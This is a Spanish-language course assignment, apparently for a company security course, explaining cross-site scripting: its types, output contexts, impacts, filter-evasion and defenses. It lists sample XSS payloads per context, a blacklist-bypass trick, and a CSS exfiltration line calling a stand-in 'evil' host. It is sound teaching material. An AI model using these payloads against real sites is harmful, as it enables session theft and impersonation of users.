![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-V%20XSS-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-1%20%C2%BFQu%C3%A9%20es%20XSS%3F-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-XSS%20(A03%3A2021%20%2F%20CWE--79)-critical)

# 🧨 Objetivo 1 — ¿Qué es XSS? (Tipos, contextos e impacto)

> ℹ️ **Nota:** Entrega del **Módulo V** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar).

---

## 1️⃣ Definición, víctima real y por qué el navegador "confía"

**XSS (Cross-Site Scripting)** es una vulnerabilidad de **inyección** donde un atacante logra que **código (normalmente JavaScript) se ejecute en el navegador de otro usuario, en el contexto (origen) del sitio vulnerable**. El sitio toma un dato no confiable y lo devuelve dentro de la página sin neutralizarlo, y el navegador lo interpreta como **código** en vez de como **texto**.

- **La víctima real es el USUARIO** (su navegador y su sesión), **no el servidor**. El servidor es solo el **vehículo** que entrega el payload; el daño ocurre en el cliente.
- El navegador **"confía"** en el script inyectado porque viene servido **desde el dominio legítimo** (mismo origen). El navegador **no distingue** el JS propio del sitio del JS inyectado: ambos corren con la **misma confianza del origen** → acceso al DOM, a las cookies (no `HttpOnly`), a `localStorage`, y pueden hacer **peticiones autenticadas como la víctima**. La *Same-Origin Policy* protege de otros orígenes, pero el payload ya está **dentro** del origen legítimo.

---

## 2️⃣ Relación con OWASP A03:2021 (Injection) y CWE-79

XSS está dentro de **OWASP Top 10 A03:2021 – Injection** (en 2021 se fusionó con la antigua categoría propia de XSS). Es una **falla de inyección** porque, igual que SQLi inyecta en una consulta, XSS inyecta en la **página**: un dato que debería ser **contenido** se interpreta como **código**.

- **CWE-79: *Improper Neutralization of Input During Web Page Generation*** — la causa raíz es **no neutralizar (escapar/codificar) la entrada al generar el HTML**.
- Se considera inyección **del lado del cliente** porque la **ejecución del código ocurre en el navegador de la víctima** (a diferencia de SQLi/RCE, que se ejecutan en el servidor). El servidor "solo" sirve el HTML envenenado.

---

## 3️⃣ Tipos: Reflejado, Almacenado (Stored) y basado en DOM

| Tipo | Dónde se inyecta | ¿Pasa por el servidor? | Ejemplo en una app de Bitsion |
|---|---|---|---|
| **Reflejado** | El payload va en la **request** (p. ej. query param) y el servidor lo **refleja** en la respuesta inmediata, sin guardarlo. | **Sí** (lo refleja, no lo persiste). Requiere que la víctima abra un **link malicioso**. | `GET /buscar?q=<payload>` que renderiza *"Resultados para `<q>`"* sin escapar. |
| **Almacenado (Stored)** | El payload se **guarda** en el servidor (BD) y se sirve a **todos** los que ven ese contenido. | **Sí** y **persiste**. No necesita link; es el **más grave** (afecta a muchos, incluso admins). | Un **comentario** en el blog: `POST /api/posts/comment` que luego se renderiza sin escapar a todo el que ve el post. |
| **Basado en DOM** | La inyección ocurre **enteramente en el cliente**: JS del front toma un dato controlable (p. ej. `location.hash`) y lo escribe en el DOM con un **sink** peligroso. | **No necesariamente** (el payload puede no llegar nunca al servidor). | SPA React/Angular que hace `el.innerHTML = location.hash` o `dangerouslySetInnerHTML` con datos de la URL. |

---

## 4️⃣ Contextos de salida y payload por contexto

Cada contexto necesita una **codificación distinta**; por eso la defensa es *output encoding* **según el contexto**:

| Contexto | Ejemplo de salida | Payload que funciona |
|---|---|---|
| **Cuerpo HTML** | `<div>DATO</div>` | `<img src=x onerror=alert(document.domain)>` |
| **Atributo HTML** | `<input value="DATO">` | `"><svg onload=alert(1)>`  (o `" onmouseover="alert(1)` para quedarse en el atributo) |
| **JavaScript** (dentro de `<script>`) | `var x = 'DATO';` | `';alert(1)//`  (o `</script><script>alert(1)</script>`) |
| **URL / `href`** | `<a href="DATO">` | `javascript:alert(1)` |
| **CSS** | `<style>... DATO ...</style>` | `</style><script>alert(1)</script>`  (o exfiltrar con `background:url(//evil/?c=...)`) |

---

## 5️⃣ Impactos reales (más allá del `alert`)

1. **Robo de sesión / tokens:** leer `document.cookie` o `localStorage` y exfiltrarlos → el atacante **suplanta** a la víctima.
2. **Acciones en nombre de la víctima:** el JS inyectado hace **requests autenticados** (cambiar email/clave, transferir, publicar, aprobar) con la sesión de la víctima. A diferencia de CSRF, es **mismo origen**, así que `SameSite` y los tokens anti-CSRF **no lo frenan**.
3. **Keylogging y phishing dentro del dominio legítimo:** capturar lo que la víctima tipea o inyectar un **formulario de login falso** en la página real → la víctima confía porque la **URL y el certificado son auténticos**.
4. *(Extra)* **Defacement, redirección, y gusanos XSS** (un stored XSS que se auto-propaga, estilo Samy en MySpace).

**¿Por qué `HttpOnly` no elimina el riesgo?** `HttpOnly` impide que **JavaScript lea** la cookie (frena la **exfiltración directa** del token), pero **no impide que el JS inyectado haga peticiones autenticadas**: el navegador adjunta la cookie **solo** en cada request al origen. Es decir, el atacante igual puede **actuar como la víctima** desde el navegador de ella, hacer keylogging y phishing. `HttpOnly` es una **mitigación parcial**, no una cura del XSS.

---

## 6️⃣ ¿Por qué filtrar `<script>` con lista negra NO es defensa?

Porque la ejecución de JS **no depende de `<script>`**: hay decenas de vectores, y la lista negra se **evade** con mayúsculas, encoding o anidado (`<scr<script>ipt>` → al quitar el `<script>` interno queda `<script>`). La defensa correcta es **codificación de salida según el contexto** (o sanitización con **lista blanca** para HTML enriquecido), no filtrar etiquetas.

Dos payloads que **no usan `<script>`**:

```html
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>
```
(y muchos más: `<body onload=...>`, `<iframe src=javascript:...>`, `<a href=javascript:...>`, `<input autofocus onfocus=alert(1)>`, etc.)

---

## 🛡️ Conclusión / defensa correcta

- **Codificación de salida contextual** (HTML/atributo/JS/URL/CSS). En .NET Razor, la interpolación `@modelo` ya codifica HTML por defecto; el peligro es `@Html.Raw`.
- **Sanitización con lista blanca** (p. ej. HtmlSanitizer) cuando hay que permitir HTML.
- **CSP** como defensa en profundidad (bloquea scripts inline/externos no permitidos).
- **Cookies `HttpOnly` + `Secure` + `SameSite`** para reducir el impacto (no para "arreglar" el XSS).
- **Nunca** confiar en blacklists de etiquetas.
